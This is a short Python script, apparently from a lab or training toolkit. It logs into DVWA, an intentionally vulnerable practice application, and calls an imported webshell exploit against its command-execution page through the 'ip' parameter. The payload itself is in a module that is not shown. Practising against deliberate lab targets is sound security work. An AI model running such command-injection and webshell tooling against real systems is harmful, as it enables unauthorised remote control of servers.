from run import login_dvwa, BASE_URL
from exploit.webshell import webshell

login_dvwa(BASE_URL)
webshell(
    url=f"{BASE_URL}/vulnerabilities/exec/",
    parameter="ip",
    extra_fields={"Submit": "Submit"},
)